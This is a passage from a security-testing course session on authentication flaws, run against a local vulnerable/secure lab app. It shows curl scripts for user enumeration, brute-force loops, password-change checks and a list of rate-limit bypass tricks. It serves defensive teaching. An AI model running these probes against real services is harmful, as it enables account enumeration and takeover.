# Session 3: Authentication Resilience, Session Lifecycle and JWT Verification

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/security-testing-owasp/session-3-en.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>View Course Material (PDF)</a>
  <a href="https://github.com/gdatcu/qualiadept-security-testing-owasp" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M12 2A10 10 0 0 0 2 12c0 4.42 2.87 8.17 6.84 9.5.5.08.66-.23.66-.5v-1.69c-2.77.6-3.36-1.34-3.36-1.34-.46-1.16-1.11-1.47-1.11-1.47-.91-.62.07-.6.07-.6 1 .07 1.53 1.03 1.53 1.03.87 1.52 2.34 1.07 2.91.83.09-.65.35-1.09.63-1.34-2.22-.25-4.55-1.11-4.55-4.92 0-1.11.38-2 1.03-2.71-.1-.25-.45-1.29.1-2.64 0 0 .84-.27 2.75 1.02.79-.22 1.65-.33 2.5-.33.85 0 1.71.11 2.5.33 1.91-1.29 2.75-1.02 2.75-1.02.55 1.35.2 2.39.1 2.64.65.71 1.03 1.6 1.03 2.71 0 3.82-2.34 4.66-4.57 4.91.36.31.69.92.69 1.85V21c0 .27.16.59.67.5C19.14 20.16 22 16.42 22 12A10 10 0 0 0 12 2z"/></svg>FinPulse Vulnerable/Secure Lab (GitHub)</a>
</div>

In the first two sessions you built the FinPulse map (Session 1) and checked what the server sends "by default" (Session 2). Now you walk through the application's front door: the **login**. Authentication answers the question "who are you?", and session management decides **for how long** and **how safely** the answer to that question remains valid. A single defect here (an over-talkative error message, a logout that revokes nothing, a predictable reset token, a JWT accepted without a signature) turns a guessed password or a copied token into a compromised account, often without any trace in the logs. This is category **A07** in the OWASP Top 10, in both the 2021 and the 2025 editions.

**By the end of this session you will be able to:**

- explain the difference between **identification**, **authentication**, **session** and **authorisation**, and recognise where one ends and the next begins in a real flow;
- test the login for **user enumeration** (message, status code, response time, response length) and for **brute force** and **credential stuffing**, including rate limiting with `429 Too Many Requests` and `Retry-After`;
- check the **password policy**, the **password change** (re-authentication, revoking the other sessions) and the **password reset** (random, single-use, short-lived token delivered by e-mail only);
- audit the **session lifecycle**: creating and rotating the identifier, lifetime, logout and server-side revocation, the **cookie flags** (`HttpOnly`, `Secure`, `SameSite`, `Max-Age`);
- take a **JWT** apart without online tools, understand every claim and test the classic attacks: `alg: none`, a modified signature, a weak secret guessed offline, an expired token, a non-existent user;
- compare the **vulnerable** and the **secure** mode of FinPulse, write the vulnerability reports with CVSS 4.0 and the Playwright regression tests for every problem;
- build an authentication test matrix mapped to **OWASP WSTG**, **ASVS 5.0** and **CWE**.

::: danger ⚖️ Authorised environments only
All requests in this session go **exclusively** to the local FinPulse lab (`http://localhost:3000` vulnerable, `http://localhost:3001` secure). Authentication tests are the easiest to confuse with a real attack: ten wrong passwords sent to somebody else's account, on a site you do not own, **are** an attempt at unauthorised access, whatever your intention. Never try passwords, reset codes or forged tokens against real services, not even against your own bank account "just to see whether they rate-limit". Do not paste real tokens (JWTs, cookies, HAR files) into online decoding sites: a valid token **is** a temporary password. In the lab, all accounts, passwords and secrets are fake and public.
:::

> 💡 Did you know? In the OWASP Top 10:2021 the category is called **A07 Identification and Authentication Failures**, and in the **2025** edition it stayed in **7th place**, with the name shortened to **A07 Authentication Failures**. The course syllabus numbering (2021) and the new one coincide here, so there is nothing to convert. The commands shown with the `qa@finpulse-lab:~$` prompt are part of the course scripts in `examples/s3/`. Every lab block shows the **real output** of the script, run in GitHub Actions in both modes (the `transcripts` workflow, run 48085329303, commit `175f143`, 8 December 2026; the full links of the CI runs are in 8.3). Volatile values (tokens, `jti`, timings, the Unix minute, header dates) differ on every run; the rest of the output should match what you get.

## Chapter 1: Identity, authentication and session – the tester's vocabulary 🪪

::: info 🧠 Perspective
In the Manual Testing course you tested the login like any other form: mandatory fields, validation messages, "Remember me", the redirect after success. In the automation courses (Python, Java/Kotlin) you wrote fixtures that log in once and reuse the token in every test. Now we look at the same flow like a patient attacker: what can he learn from the responses, how many times can he try, what can he do with a copied token and for how long can he use it.
:::

### 1.1 Four different questions, four different controls

A single click on "Sign in" triggers four decisions that a tester has to keep apart, because each one breaks in a different way:

![Fig. 1 — The identity chain: from "who you claim to be" to "what you are allowed to do"](/images/sessions/security-testing-owasp/sec_s3_en/fig01_identity_chain.png)
<span class="image-caption">**Fig. 1** — The identity chain: from "who you claim to be" to "what you are allowed to do":</span>

- **Identification** is the claim: "I am `alice@alpha.finpulse.test`". It proves nothing; that is why the server's answer to a non-existent identity must not differ from its answer to an existing one (Chapter 2).
- **Authentication** is the proof: the password, a TOTP code, a hardware key, a passkey. Here you test the password policy, attempt limiting, reset and MFA.
- **The session** is the "memory" of the proof: a session cookie or a token (JWT) that tells the server, on every request, that the proof has already been given. Here you test lifetime, rotation, logout, revocation and the cookie flags.
- **Authorisation** is the decision for each request: "may Alice read report 1043402?". It is the subject of Session 4 (BOLA, BFLA, RBAC).
- **Bottom line:** a defect in any link voids the links after it. A forged JWT (session) makes the best password policy (authentication) useless, and a `role` read from the token (session) breaks authorisation.

### 1.2 Stateful session vs. stateless token

| | Server-side session (stateful) | Self-contained token (stateless, e.g. JWT) |
|---|---|---|
| What the client holds | a random identifier (`sid=7f3c…`), meaningless in itself | a token that **contains** the data (`sub`, `role`, `exp`) and a signature |
| Where the truth lives | in the server's database / Redis | in the token; the server only verifies the signature |
| Logout | delete the row from the table: the identifier is worth nothing any more | the token remains valid until `exp`, **unless** the server keeps a revocation list |
| Role change | takes effect immediately | takes effect only with the next token, **if** the server reads the role from the token |
| What you test in addition | session fixation, identifier entropy | signature, algorithm, `exp`/`iss`/`aud`, revocation, trusted claims |

FinPulse uses **both channels with the same token**: the API receives `Authorization: Bearer <JWT>`, and the web UI receives the same JWT in the `fp_session` cookie. It is a very common architecture in modern SaaS applications, and that is exactly why we use it: it combines the problems of both worlds.

::: tip 💡 QualiAdept Analogy: The festival wristband
At the entrance of a festival you show your ticket and your ID card (**authentication**), then you get a wristband (**the session**). From then on, nobody asks for your ID again: the guards only look at the wristband. A tester's questions are the same as the organiser's: can the wristband be forged (JWT signature)? Can you write "VIP" on it with a marker (`"role":"admin"` in the payload)? Does the wristband expire at the end of the day (`exp`)? If somebody leaves and gives the wristband to someone else, does that person get in (logout without revocation)? And if you lost your ticket and ask for a new one at the box office, do they give it to you based on your name alone (password reset)?
:::

### 1.3 A07 mapped to the standards we use

![Fig. 2 — A07 on the map: OWASP Top 10, ASVS 5.0, WSTG and CWE](/images/sessions/security-testing-owasp/sec_s3_en/fig02_a07_map.png)
<span class="image-caption">**Fig. 2** — A07 on the map: OWASP Top 10, ASVS 5.0, WSTG and CWE:</span>

- **OWASP Top 10:** A07:2021 *Identification and Authentication Failures* → A07:2025 *Authentication Failures* (same place, shorter name).
- **ASVS 5.0** splits the subject into three chapters: **V6 Authentication** (passwords, rate limiting, MFA, reset), **V7 Session Management** (lifetime, logout, revocation, cookies) and **V9 Self-contained Tokens** (JWT validation: signature, algorithm, `exp`, audience). OAuth and OIDC have their own chapter, **V10**.
- **WSTG** has two families: `WSTG-ATHN-*` (authentication) and `WSTG-SESS-*` (session), plus `WSTG-IDNT-04` (account enumeration).
- **CWE:** CWE-204 (observable response discrepancy), CWE-307 (unlimited attempts), CWE-521 (weak password requirements), CWE-620 (unverified password change), CWE-640 (weak password recovery), CWE-613 (insufficient session expiration), CWE-614 / CWE-1004 / CWE-1275 (the `Secure`, `HttpOnly`, `SameSite` flags), CWE-347 (improper signature verification), CWE-384 (session fixation).
- **Bottom line:** every test in the session has an "address" in all these standards. In reports you write it in full: auditors, the development team and management search by different standards.

### 1.4 What "A07" means in FinPulse: the surface inventory

From the Attack Surface Matrix (Session 1) we extract the rows that concern identity. All routes are under `/api/v1/auth/`, except the profile ones, which consume the token:

| FinPulse route | What it does | What we test in S3 | WSTG |
|---|---|---|---|
| `POST /api/v1/auth/login` | e-mail + password → JWT + `fp_session` cookie | enumeration, brute force, 429, cookie, JWT | ATHN-03, IDNT-04, SESS-02 |
| `POST /api/v1/auth/logout` | ends the session | server-side revocation | SESS-06 |
| `POST /api/v1/auth/change-password` | new password for the authenticated user | re-authentication, policy, revoking the other sessions | ATHN-09, ATHN-07 |
| `POST /api/v1/auth/forgot` | requests a password reset | enumeration, exposed token | ATHN-09, IDNT-04 |
| `POST /api/v1/auth/reset` | token + new password | predictable, reusable, non-expiring token | ATHN-09 |
| `GET /api/v1/profile`, `GET /api/v1/admin/users` | consume the JWT | which tokens are accepted | SESS-10 |
| `GET /__lab/mailbox?to=…` | the lab's "inbox" (secure mode only) | where the reset link ends up | – |

> 💡 Did you know? The current Session 3 page on the platform used the routes `GET /api/v1/workspace` and `GET /api/v1/admin/audit-logs` as examples. They do not exist in the FinPulse lab; the real equivalents are `GET /api/v1/profile` (any authenticated user) and `GET /api/v1/admin/users` (an administration route). The idea of the tests is the same.

## Chapter 2: The login under the magnifying glass – enumeration, brute force and rate limiting 🔐

::: info 🧠 Perspective
The login is the only route of the application that anybody on the Internet can call as often as they like, without any account. That is why an attacker's first two questions are banal: "does this account exist?" and "how many passwords can I try?". If the application answers the first and does not limit the second, the rest of the attack is just a matter of time and of password lists leaked from other breaches.
:::

### 2.1 User enumeration: all the "oracles"

Enumeration means that the application tells you, directly or indirectly, whether an e-mail address has an account. The error message is only the most obvious channel:

![Fig. 3 — Enumeration oracles: six places where the application can "talk"](/images/sessions/security-testing-owasp/sec_s3_en/fig03_enum_oracles.png)
<span class="image-caption">**Fig. 3** — Enumeration oracles: six places where the application can "talk":</span>

- **The message:** "User not found" vs. "Wrong password". The most frequent and the easiest to test.
- **The status code:** `404` for a non-existent account and `401` for a wrong password, even with identical messages.
- **The response time:** if the server no longer computes the password hash for a non-existent account, the response comes visibly faster. With bcrypt or Argon2, the difference is tens or hundreds of milliseconds.
- **The length and structure of the response:** an extra field, an extra `Set-Cookie` header, a different redirect.
- **The other doors:** the "Forgot password" form ("No account with this e-mail"), sign-up ("E-mail already in use"), friend-finding or availability-check APIs (Bonus B.3, Twitter).
- **Bottom line:** the enumeration test compares **pairs** of responses on all these channels, not just the text shown in the UI.

::: info 🧪 FinPulse Lab: login enumeration, vulnerable vs. secure
The script `s3_01_login_enum.sh` sends three login requests (non-existent account, wrong password, incomplete body) and then measures the response time for three attempts on each type of account.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"nobody@alpha.finpulse.test","password":"x"}'
{"error":"invalid_credentials","message":"User not found"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"wrong-pw"}'
{"error":"invalid_credentials","message":"Wrong password"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test"}'
{"error":"bad_request","message":"email and password are required"}
HTTP 400

qa@finpulse-lab:~$ for e in nobody@alpha.finpulse.test alice@alpha.finpulse.test; \
  do for i in 1 2 3; do curl -s -o /dev/null -w \
  "$e  %{http_code}  %{time_total}s\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"$e\",\"password\":\"wrong-$i\"}"; done; done
nobody@alpha.finpulse.test  401  0.000743s
nobody@alpha.finpulse.test  401  0.000722s
nobody@alpha.finpulse.test  401  0.001204s
alice@alpha.finpulse.test  401  0.000756s
alice@alpha.finpulse.test  401  0.000731s
alice@alpha.finpulse.test  401  0.000718s
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"nobody@alpha.finpulse.test","password":"x"}'
{"error":"invalid_credentials","message":"Invalid email or password"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"wrong-pw"}'
{"error":"invalid_credentials","message":"Invalid email or password"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test"}'
{"error":"bad_request","message":"email and password are required"}
HTTP 400

qa@finpulse-lab:~$ for e in nobody@alpha.finpulse.test alice@alpha.finpulse.test; \
  do for i in 1 2 3; do curl -s -o /dev/null -w \
  "$e  %{http_code}  %{time_total}s\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"$e\",\"password\":\"wrong-$i\"}"; done; done
nobody@alpha.finpulse.test  401  0.454995s
nobody@alpha.finpulse.test  401  0.472617s
nobody@alpha.finpulse.test  401  0.460170s
alice@alpha.finpulse.test  401  0.466322s
alice@alpha.finpulse.test  401  0.465055s
alice@alpha.finpulse.test  401  0.466167s
```

- **The messages:** in vulnerable mode, the non-existent account gets `401` with `"message":"User not found"`, and the wrong password for Alice gets `401` with `"message":"Wrong password"`. The status code is the same, but the message confirms that `alice@alpha.finpulse.test` exists. In secure mode, both get exactly the same body: `{"error":"invalid_credentials","message":"Invalid email or password"}`.
- **The incomplete body** (password missing) gets `400` with `email and password are required` in both modes: format validation must not depend on whether the account exists, and here it does not.
- **The timing:** in vulnerable mode, passwords are stored with MD5 (Session 7), a hash computed in microseconds, so the time difference between the two branches is negligible and "hidden" by network noise. In secure mode, both branches compute an **Argon2id** hash (for a non-existent account, against a precomputed fake hash, `DUMMY_HASH`), so both take a comparable time, in the order of hundreds of milliseconds. In the reference CI run: vulnerable ≈ 0.7–1.2 ms on both branches, secure ≈ 455–473 ms on both branches (timings differ on every run; what matters is that the branches are equal to each other, not the absolute value). In real applications with bcrypt, exactly the "unknown account, skip the hash" branch produces the most reliable timing enumeration.
:::

::: warning 🕵️ Tester's Eye: Measure time properly, not once
A single `time_total` proves nothing: the network, caches and the garbage collector can produce differences larger than the one you are looking for. Send at least 10–20 requests for each type of account, alternating them, and compare the **median**, not the mean. Always use the same wrong password, of the same length. If the median for "existing account" is consistently tens of milliseconds higher, you have a timing oracle. Mind the rate limiting: in secure mode, after 5 failures for the same account and IP you get `429`, which also has a different response time; use different accounts or reset the lab (`POST /__lab/reset`).
:::

### 2.2 Brute force, password spraying, credential stuffing

| Attack | What the attacker tries | Which limit stops it |
|---|---|---|
| **Brute force** | many passwords for **one** account | limit per account (and per account + IP), progressive temporary lockout |
| **Password spraying** | **one** frequent password (`Spring2026!`) for many accounts | limit per IP and per network, pattern detection, MFA |
| **Credential stuffing** | **real** e-mail + password pairs leaked from other breaches | breached-password checks, MFA, bot detection, limit per IP / ASN |
| **Brute force on codes** | all 6-digit codes of a reset or OTP | limit per code / per account, short expiry, invalidation after N attempts (Bonus B.2, Instagram) |

![Fig. 4 — Brute force vs. credential stuffing: which limiting key stops each attack](/images/sessions/security-testing-owasp/sec_s3_en/fig04_attack_shapes.png)
<span class="image-caption">**Fig. 4** — Brute force vs. credential stuffing: which limiting key stops each attack:</span>

- On the left, **brute force**: one account, thousands of passwords. A limit on the key `email|IP` (as in secure FinPulse) stops it after 5 attempts.
- In the middle, **password spraying**: the same password on hundreds of accounts. Each account gets a single attempt, so the per-account limit never fires; you need a per-IP limit or global detection.
- On the right, **credential stuffing** distributed over hundreds of IPs: neither the per-account nor the per-IP limit is enough on its own; MFA, breached-password checks and bot signals matter here.
- **Bottom line:** when you report "rate limiting OK", state the **key** you tested (account, IP, account + IP) and which scenario remains uncovered.

### 2.3 Rate limiting: 429, Retry-After and the sliding window

Rate limiting has a standard signal: **`429 Too Many Requests`** (RFC 6585), ideally with the **`Retry-After`** header that tells the client after how many seconds it may retry. An endlessly repeated `401` is **not** rate limiting; neither is a `200` with an error message in the body, nor an unexplained `403` or `503`.

![Fig. 5 — The 60-second sliding window in secure FinPulse](/images/sessions/security-testing-owasp/sec_s3_en/fig05_rate_limit_window.png)
<span class="image-caption">**Fig. 5** — The 60-second sliding window in secure FinPulse:</span>

- For each `email|IP` key, the server keeps the list of the moments of the **failed** attempts in the last 60 seconds.
- Failed attempts 1–5 get `401` (wrong password). Before the sixth, the list already has 5 entries, so the response is `429` with `Retry-After: 60`, **even if the password is correct**: otherwise the attacker would know exactly when he guessed it.
- A successful login (before the lockout) clears the list for that key.
- The e-mail address is lower-cased before the key is built, so `VERA@Alpha.FinPulse.test` and `vera@alpha.finpulse.test` share the same counter.
- **Bottom line:** the sliding window is simple and predictable; in production it is combined with per-IP limits, progressive lockouts (30 s, 1 min, 5 min…) and alerting.

::: info 🧪 FinPulse Lab: brute force and 429, vulnerable vs. secure
The script `s3_02_rate_limit.sh` sends six wrong passwords for Vera, then the correct password, then an upper-case variant of the e-mail address and, at the end, a correct login for Alice from the same IP.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ for i in 1 2 3 4 5 6; do printf "attempt %s -> " $i; curl -s -o \
  /dev/null -w "%{http_code}\n" -X POST "http://localhost:3000/api/v1/auth/login" \
  -H 'Content-Type: application/json' -d \
  "{\"email\":\"vera@alpha.finpulse.test\",\"password\":\"wrong-$i\"}"; done
attempt 1 -> 401
attempt 2 -> 401
attempt 3 -> 401
attempt 4 -> 401
attempt 5 -> 401
attempt 6 -> 401

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3000/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"vera@alpha.finpulse.test","password":"Viewer#2026"}' | grep -iE \
  '^(HTTP|retry-after)|^\{' | short
HTTP/1.1 200 OK
{"token":"eyJhbGciO…","user":{"id":1003,"email":"vera@alpha.finpulse.test","role":"viewe
r","tenantId":"t-alpha","displayName":"Vera Stan"}}

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "VERA@Alpha.FinPulse.test -> %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"VERA@Alpha.FinPulse.test","password":"Viewer#2026"}'
VERA@Alpha.FinPulse.test -> 200

qa@finpulse-lab:~$ curl -s -o /dev/null -w "alice (same IP) -> %{http_code}\n" -X \
  POST "http://localhost:3000/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}'
alice (same IP) -> 200
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ for i in 1 2 3 4 5 6; do printf "attempt %s -> " $i; curl -s -o \
  /dev/null -w "%{http_code}\n" -X POST "http://localhost:3001/api/v1/auth/login" \
  -H 'Content-Type: application/json' -d \
  "{\"email\":\"vera@alpha.finpulse.test\",\"password\":\"wrong-$i\"}"; done
attempt 1 -> 401
attempt 2 -> 401
attempt 3 -> 401
attempt 4 -> 401
attempt 5 -> 401
attempt 6 -> 429

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3001/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"vera@alpha.finpulse.test","password":"Viewer#2026"}' | grep -iE \
  '^(HTTP|retry-after)|^\{' | short
HTTP/1.1 429 Too Many Requests
Retry-After: 60
{"error":"too_many_requests","message":"Too many login attempts. Try again later."}

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "VERA@Alpha.FinPulse.test -> %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"VERA@Alpha.FinPulse.test","password":"Viewer#2026"}'
VERA@Alpha.FinPulse.test -> 429

qa@finpulse-lab:~$ curl -s -o /dev/null -w "alice (same IP) -> %{http_code}\n" -X \
  POST "http://localhost:3001/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}'
alice (same IP) -> 200
```

- **Vulnerable:** all six attempts get `401`, and the correct password sent right after gets `200` and a token. There is no limit at all: an attacker can try entire password lists.
- **Secure:** attempts 1–5 get `401`, the sixth gets `429`. The correct password sent right after still gets `429 Too Many Requests` with `Retry-After: 60` and `{"error":"too_many_requests","message":"Too many login attempts. Try again later."}`.
- **The upper-case variant** of the e-mail gets `429` in secure mode (the counter is shared) and `200` in vulnerable mode.
- **Alice, from the same IP,** gets `200` in both modes: the limit is per `email|IP`, it does not lock out other users of the same network. It is a correct design choice against brute force, but it also means that **password spraying** from a single IP is not limited by this rule; record it as a residual risk in the report.
:::

::: warning 🕵️ Tester's Eye: Five ways to bypass a limit, to check on staging
For every limit you find, try (only on your own test environment) the variations that bypass it most often: (1) the same address with upper case, surrounding spaces or a `+tag` (`vera+1@…`); (2) client-controlled IP headers (`X-Forwarded-For`, `X-Real-IP`), if the application sits behind a misconfigured proxy; (3) another login channel for the same account (the mobile app, an old `/api/v0/` API, SSO); (4) **parallel** requests sent before the server manages to increment the counter (see the Instagram incident in the Bonus and the race conditions in Session 7); (5) resetting the counter through a successful login on another account from the same IP. In FinPulse, variation (1) is covered, and variation (2) does not apply (the key uses the real address of the connection).
:::

![Photo 1 — A combination padlock](/images/sessions/security-testing-owasp/photos/sec_s3_padlock.jpg)
<span class="image-caption">**Photo 1** — A combination padlock. A four-digit combination has 10,000 values: few for an attacker who can try without limits, many for one who is stopped after 5 attempts. Rate limiting turns a small search space into one that cannot be covered. Source: Henry Söderlund, Wikimedia Commons, licence CC BY 2.0 (https://commons.wikimedia.org/wiki/File:Padlock_zero_by_Henry_S%C3%B6derlund.jpg).</span>

::: info 🧪 Reflection exercise
An application's reset code has 6 digits (1,000,000 values) and expires after 10 minutes. The application allows 200 attempts per minute per IP. How many IPs does an attacker need to cover the whole code space before it expires? Which additional limit would make the attack impossible, whatever the number of IPs? (Hint: Bonus B.2.)
:::

## Chapter 3: Passwords – policy, storage and change 🔑

::: info 🧠 Perspective
The password is the oldest authentication factor in computing and, statistically, the weakest. As a tester you cannot change users' behaviour, but you can check whether the application protects them from their own choices (the policy), whether it stores passwords correctly (storage, covered in detail in Session 7) and whether the sensitive moments (change and reset) require additional proof.
:::

![Photo 2 — Fernando J. Corbató](/images/sessions/security-testing-owasp/photos/sec_s3_corbato.jpg)
<span class="image-caption">**Photo 2** — Fernando J. Corbató (1926–2019), Turing Award laureate. The CTSS system developed at MIT under his leadership in the early 1960s is considered one of the first to use passwords for user accounts. Decades later, Corbató himself described passwords as a solution that had become "kind of a nightmare". Source: Jason Dorfman, MIT CSAIL photographer, Wikimedia Commons, licence CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:Fernando_Corbato.jpg).</span>

### 3.1 The modern password policy: length and block lists, not "symbols"

Current guidance has changed radically compared with the "one upper-case letter, one digit, one symbol, change every 90 days" rules. NIST SP 800-63B (revision 4, published in 2025) and OWASP ASVS 5.0 (chapter V6) converge on a few simple rules:

| Rule | What you check as a tester | Where in the standards |
|---|---|---|
| Sufficient **minimum length** (ASVS: at least 8, 15 recommended; NIST: 15 for a password used as the only factor) | a 7-character password is rejected; a 64-character one is accepted | ASVS V6.2, NIST 800-63B |
| Generous **maximum length** (at least 64 characters), no silent truncation | a long passphrase works at login exactly as it was set | ASVS V6.2 |
| **No mandatory composition rules** | "correcthorsebatterystaple-2026" is accepted | NIST 800-63B |
| **Check against breached / common passwords** | `Password123!`, `Qwerty123456`, the application's name are rejected | ASVS V6.2, NIST 800-63B |
| **No forced periodic expiry** (only on suspected compromise) | no "change every 90 days" rule | NIST 800-63B |
| **Pasting from a password manager allowed** | the field does not block `paste` | ASVS V6.2 |

Secure FinPulse applies a simplified variant, for the lab: **at least 12 characters** and a block list of 10 passwords (among them `Password123!`, `Qwerty123456`, `Parola123456`, `FinPulse2026!`, but also the public passwords of the test accounts `Alpha#2026` and `Admin#2026`), compared case-insensitively. The error message is explicit and useful: `Password must be at least 12 characters and not a commonly used password`.

> 💡 Did you know? To check for breached passwords, many applications use the **Pwned Passwords** service (Have I Been Pwned) through the **k-anonymity** model: the application sends only the first 5 characters of the password's SHA-1 hash and receives the list of suffixes that start that way, so the password never leaves the server. As a tester, you check that the integration exists and that a failure of the external service does not block sign-up completely (a controlled and documented *fail open*, or a *fail closed*, but decided consciously).

### 3.2 Changing the password: three mandatory controls

Changing the password looks like a trivial feature, but it is exactly what an attacker does as soon as he has a session: he changes the password to lock the owner out. That is why the flow has three controls:

![Fig. 6 — A correct password change: re-authentication, policy, revoking every session](/images/sessions/security-testing-owasp/sec_s3_en/fig06_password_change.png)
<span class="image-caption">**Fig. 6** — A correct password change: re-authentication, policy, revoking every session:</span>

- **(1) Re-authentication:** the request must contain the **current password** (or an MFA factor). Without it, anyone holding a stolen token (an unlocked laptop, an XSS, a HAR file) can take over the account permanently.
- **(2) The policy:** the new password goes through the same rules as at sign-up.
- **(3) Revocation:** every existing session of the user (other browsers, the phone, the token the attacker stole) becomes invalid. In secure FinPulse, each user has a `tokenVersion` counter; the JWT contains the `ver` claim, and on a password change the counter is incremented, so any token issued before is rejected with `Token revoked`.
- **(4) Notification:** the user receives a "your password was changed" e-mail (to be checked in the test inbox).
- **Bottom line:** the password-change test needs **two sessions** open at the same time: one from which you change the password and one on which you check that it has died.

::: info 🧪 FinPulse Lab: changing the password, vulnerable vs. secure
The script `s3_05_change_password.sh` opens two sessions for Alice (`T1`, `T2`), tries four password changes from `T1` (without the current password, with a wrong current password, with a weak new password, correctly), then checks `T2` and logs in with the old and with the new password.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ T1=$(login alice@alpha.finpulse.test 'Alpha#2026'); T2=$(login \
  alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"ghicit","newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Password123!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $T2"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ for pw in 'Alpha#2026' 'Alpha#2026-Rotated!'; do curl -s -o \
  /dev/null -w "login with $pw -> %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"alice@alpha.finpulse.test\",\"password\":\"$pw\"}"; done
login with Alpha#2026 -> 401
login with Alpha#2026-Rotated! -> 200
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ T1=$(login alice@alpha.finpulse.test 'Alpha#2026'); T2=$(login \
  alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"newPassword":"Alpha#2026-Rotated!"}'
{"error":"bad_request","message":"currentPassword and newPassword are required"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"ghicit","newPassword":"Alpha#2026-Rotated!"}'
{"error":"invalid_credentials","message":"Current password is incorrect"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Password123!"}'
{"error":"weak_password","message":"Password must be at least 12 characters and not a co
mmonly used password"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
